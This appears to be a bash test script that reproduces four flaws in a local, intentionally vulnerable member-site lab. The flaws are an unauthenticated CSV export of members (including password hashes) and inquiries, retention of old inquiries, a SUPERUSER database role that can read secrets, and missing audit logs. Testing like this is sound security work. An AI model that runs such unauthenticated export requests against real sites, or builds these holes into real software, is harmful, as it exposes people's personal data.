#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24000}"
DIRECT_PORT="${LAB_DIRECT_PORT:-24001}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# 期待する HTTP ステータスと一致しなければ止める（引数は必ず3つ）
expect_code() {
  if [[ "$#" -ne 3 ]]; then
    echo "FAIL: expect_code needs 3 arguments, got $#" >&2
    exit 1
  fi
  if [[ "$1" != "$2" ]]; then
    echo "FAIL: $3: expected HTTP $2, got $1" >&2
    exit 1
  fi
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-site-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-member-site-lab did not become ready on ${BASE_URL} (another service may be using the port)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM lab_audit_events;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read lab_audit_events count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Layer 1: vulnerable site component (demo_sitekit 2.3.0) exports data without login ==="
code="$(curl -s -o "$TMP_DIR/members.csv" -w '%{http_code}' -m 5 "${BASE_URL}/sitekit/export?dataset=members&format=csv")"
expect_code "$code" "200" "unauthenticated CSV export of members"
code="$(curl -s -o "$TMP_DIR/inquiries.csv" -w '%{http_code}' -m 5 "${BASE_URL}/sitekit/export?dataset=inquiries&format=csv")"
expect_code "$code" "200" "unauthenticated CSV export of inquiries"

python3 - "$TMP_DIR/members.csv" "$TMP_DIR/inquiries.csv" <<'PY'
import csv, pathlib, sys

members = list(csv.DictReader(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").splitlines()))
inquiries = list(csv.DictReader(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8").splitlines()))
codes = [m.get("member_code") for m in members]
if codes != ["M-0001", "M-0002", "M-0003", "M-0004"]:
    sys.exit(f"FAIL: expected 4 members in unauthenticated export, got {codes}")
if members[0].get("full_name") != "山田 太郎" or not (members[0].get("password_hash") or "").startswith("$2"):
    sys.exit("FAIL: expected name and protected password of M-0001 in unauthenticated export")
if members[3].get("member_status") != "provisional":
    sys.exit("FAIL: expected provisional member M-0004 in unauthenticated export")
names = [q.get("full_name") for q in inquiries]
if "伊藤 美咲" not in names or "高橋 誠" not in names:
    sys.exit(f"FAIL: expected recent and old inquiries in unauthenticated export, got {names}")
print(f"REPRODUCED [1]: without login, format=csv returned {len(members)} members (incl. protected passwords) and {len(inquiries)} inquiries.")
PY

# 参考：JSON 形式の分岐だけは管理者確認がある（形式によって確認が抜ける、という部品の不具合）
code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 "${BASE_URL}/sitekit/export?dataset=members&format=json")"
expect_code "$code" "401" "unauthenticated JSON export (only the JSON branch checks login)"
version="$(curl -fsS -m 5 "${BASE_URL}/ready" | python3 -c 'import sys,json; print(json.load(sys.stdin)["components"]["demo_sitekit"])')"
echo "INFO [1]: JSON branch returns 401, but the CSV branch skips the check. demo_sitekit version on /ready = ${version}"

echo "=== [2] Layer 2: past inquiries beyond the retention period remain on the website DB ==="
python3 - "$TMP_DIR/inquiries.csv" <<'PY'
import csv, pathlib, sys

rows = list(csv.DictReader(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").splitlines()))
old = [r["inquiry_code"] for r in rows if r.get("inquiry_code") in ("Q-0001", "Q-0002", "Q-0003")]
if old != ["Q-0001", "Q-0002", "Q-0003"]:
    sys.exit(f"FAIL: expected 3 past inquiries reachable from the website, got {old}")
print("REPRODUCED [2]: 3 past inquiries (received 400-1200 days ago) were still reachable through the website.")
PY
old_count="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM site_inquiries WHERE received_at < now() - interval '365 days';")"
if [[ "$old_count" != "3" ]]; then
  echo "FAIL: expected 3 past inquiries in site_inquiries, got '${old_count}'" >&2
  exit 1
fi

echo "=== [3] Layer 3: direct app port is published and the app DB role is SUPERUSER ==="
direct_resp="$(curl -sS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-member-site-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct app port ${DIRECT_PORT} to serve jusnity-member-site-lab" >&2
  exit 1
fi
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected lab_web_app to be SUPERUSER on vulnerable main, got '${is_super}'" >&2
  exit 1
fi
secret="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT count(*) FROM lab_ops_secrets").fetchone()[0])')"
if [[ "$secret" != "2" ]]; then
  echo "FAIL: expected the app role to read lab_ops_secrets on vulnerable main, got '${secret}'" >&2
  exit 1
fi
echo "REPRODUCED [3]: direct port ${DIRECT_PORT} is open, the app DB role is SUPERUSER and can read lab_ops_secrets."

echo "=== [4] Layer 4: export attempts leave no audit trail ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_site -t -A -c "SELECT count(*) FROM lab_audit_events;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new audit events on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: 3 export requests were made, new rows in lab_audit_events = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
